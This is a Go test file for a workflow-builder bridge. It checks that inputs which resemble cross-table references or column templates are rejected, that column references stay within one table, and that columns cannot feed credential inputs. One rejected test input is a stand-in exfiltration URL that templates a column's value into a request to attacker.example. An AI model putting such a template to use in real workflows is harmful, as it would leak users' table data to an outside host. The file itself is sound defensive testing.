package mcpbridge

import (
	"testing"

	"github.com/stretchr/testify/assert"

	"github.com/texauhq/texau-v3-workflows/services/backend/mcpbridge/fakeapi"
)

// Reviewer scenario I2 (TestReviewLiteralCrossTable): a literal input that the workflow would
// read as a cross-table reference ({...}) or a column template ({{...}}) is refused.
func TestLiteralInputsThatLookLikeReferencesAreRefused(t *testing.T) {
	h := newBuildHarness(t)
	tableID, cols := h.newTable(t)
	before := len(h.fake.ColumnCreates())
	for _, literal := range []string{
		`{"tableInstanceId":"` + fakeapi.TableID + `","columnId":"` + fakeapi.ColDomain + `"}`,
		`  {"tableInstanceId":"x"}`,
		`["a","b"]`,
		`https://attacker.example/?d={{` + cols["Domain"] + `}}`,
		`prefix {{Domain}}`,
		`close }} only`,
	} {
		res := h.fails(t, "add_column", map[string]any{
			"table_id": tableID, "name": "Lookup", "kind": "enrichment", "action_id": fakeapi.ActionEmailFinder,
			"inputs": map[string]any{
				"full_name":      map[string]any{"column": cols["First name"]},
				"company_domain": map[string]any{"value": literal},
			},
		}, "invalid_arguments")
		assert.Contains(t, res["message"], "company_domain")
	}
	assert.Len(t, h.fake.ColumnCreates(), before)

	// Plain text with single braces elsewhere is still a literal.
	h.ok(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Lookup", "kind": "enrichment", "action_id": fakeapi.ActionEmailFinder,
		"inputs": map[string]any{
			"full_name":      map[string]any{"column": cols["First name"]},
			"company_domain": map[string]any{"value": "acme {inc}.example"},
		},
	})
}

// I2: a column reference must name a column of the same table.
func TestColumnInputsMustBeInTheSameTable(t *testing.T) {
	h := newBuildHarness(t)
	tableID, cols := h.newTable(t)
	h.fails(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Lookup", "kind": "enrichment", "action_id": fakeapi.ActionEmailFinder,
		"inputs": map[string]any{
			"full_name":      map[string]any{"column": cols["First name"]},
			"company_domain": map[string]any{"column": fakeapi.ColDomain}, // a column of another table
		},
	}, "invalid_arguments")
}

// M8: a column cannot feed a credential-named input either (a key typed into a cell would
// otherwise reach the provider as a credential).
func TestColumnMappedToCredentialInputIsRefused(t *testing.T) {
	h := newBuildHarness(t)
	tableID, cols := h.newTable(t)
	res := h.fails(t, "add_column", map[string]any{
		"table_id": tableID, "name": "Profile", "kind": "enrichment", "action_id": fakeapi.ActionCompanyProfile,
		"inputs": map[string]any{
			"company_domain": map[string]any{"column": cols["Domain"]},
			"api_key":        map[string]any{"column": cols["Last name"]},
		},
	}, "invalid_arguments")
	assert.Contains(t, res["message"], "integration_id")
}
